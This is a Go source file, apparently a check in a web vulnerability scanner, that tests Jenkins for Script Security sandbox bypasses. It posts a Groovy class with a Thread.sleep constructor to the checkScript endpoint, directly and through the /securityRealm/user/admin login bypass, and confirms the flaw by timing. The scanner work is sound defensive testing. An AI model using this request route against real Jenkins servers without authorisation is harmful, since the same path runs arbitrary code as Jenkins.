package apps

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(JenkinsSandbox{}) }

const (
	ruleJenkinsSandbox     = "app.jenkins.cve-2019-1003029"
	ruleJenkinsSandboxGET  = "app.jenkins.cve-2019-1003000"
	jenkinsCheckScriptPath = "/descriptorByName/org.jenkinsci.plugins.scriptsecurity.sandbox.groovy.SecureGroovyScript/checkScript"
)

// JenkinsSandbox checks the Jenkins Script Security plugin for two sandbox
// bypasses in its script check (checkScript): CVE-2019-1003000 (before
// 1.50, by GET) and CVE-2019-1003029 (before 1.54): a script checked in the
// sandbox has its classes built, constructors and all, outside it, so
// anyone who may read Jenkins (anonymous read is common) runs code as
// Jenkins. Exploited widely (with CVE-2018-1000861, which reaches the check
// past the login).
//
// On Jenkins (its X-Jenkins header), it posts the check a script defining a
// class whose constructor calls Thread.sleep(n): the answer delayed as
// asked (inject.ConfirmDelay: a 0 control, the delay doubled) is
// CVE-2019-1003029; the same by GET, which 1.50 refused, is
// CVE-2019-1003000. It asks the check directly and, refused, through
// /securityRealm/user/admin/ (CVE-2018-1000861's path past the login).
type JenkinsSandbox struct{}

func (JenkinsSandbox) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.jenkins-sandbox",
		Name: "Jenkins Script Security sandbox bypass (CVE-2019-1003029, CVE-2019-1003000)",
		Description: "On Jenkins, has Script Security's checkScript check a class whose constructor calls Thread.sleep(n): " +
			"the answer delayed as asked (confirmed with controls and the delay doubled) means anyone who can read Jenkins runs code.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "jenkins", "java", "rce", "sandbox"},
		Rules:         []string{ruleJenkinsSandbox, ruleJenkinsSandboxGET},
	}
}

func (JenkinsSandbox) Run(ctx context.Context, env *engine.Env) error {
	root, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/login"}).String())
	if err != nil || root.Response.Header.Get("X-Jenkins") == "" {
		return nil
	}
	script := func(secs int) string {
		return fmt.Sprintf("public class YawastProbe { public YawastProbe() { Thread.sleep(%d) } }", secs*1000)
	}
	for _, prefix := range []string{"", "/securityRealm/user/admin"} {
		found := false
		endpoint := env.Target.ResolveReference(&url.URL{Path: prefix + jenkinsCheckScriptPath}).String()
		for _, m := range []struct {
			method, rule string
		}{{http.MethodPost, ruleJenkinsSandbox}, {http.MethodGet, ruleJenkinsSandboxGET}} {
			if err := ctx.Err(); err != nil {
				return err
			}
			var last *httpx.Exchange
			res, ok, err := inject.ConfirmDelay(ctx, env.Settings.TimeDelay, func(ctx context.Context, secs int) (time.Duration, error) {
				form := url.Values{"sandbox": {"true"}, "value": {script(secs)}}
				var req *http.Request
				var rerr error
				if m.method == http.MethodPost {
					req, rerr = http.NewRequestWithContext(ctx, http.MethodPost, endpoint, strings.NewReader(form.Encode()))
					if rerr == nil {
						req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
					}
				} else {
					req, rerr = http.NewRequestWithContext(ctx, http.MethodGet, endpoint+"?"+form.Encode(), nil)
				}
				if rerr != nil {
					return 0, rerr
				}
				ex, err := env.HTTP.Do(req)
				if err != nil {
					return 0, err
				}
				if secs > 0 && last == nil {
					last = ex
				}
				return ex.Duration, nil
			})
			if err != nil || !ok || last == nil {
				continue
			}
			ev := last.Evidence()
			ev.Payload = "value=" + script(res.Seconds)
			ev.Data = map[string]string{"timings": fmt.Sprint(res.Observed), "method": m.method, "version": root.Response.Header.Get("X-Jenkins"),
				"shown": fmt.Sprintf("Script Security's check (%s) built a class of the script, and ran its constructor's Thread.sleep(n), "+
					"outside the sandbox: the answer was delayed as asked (%v, with controls and the delay doubled)", m.method, res.Observed)}
			if prefix != "" {
				ev.Data["path"] = "through /securityRealm/user/admin/ (CVE-2018-1000861), the check refused directly"
			}
			env.Emit(finding.Finding{RuleID: m.rule, Confidence: finding.ConfidenceFirm,
				Location: finding.Location{URL: endpoint, Method: m.method, Parameter: "value", ParameterIn: "body"}, Evidence: ev})
			found = true
		}
		if found {
			return nil
		}
	}
	return nil
}
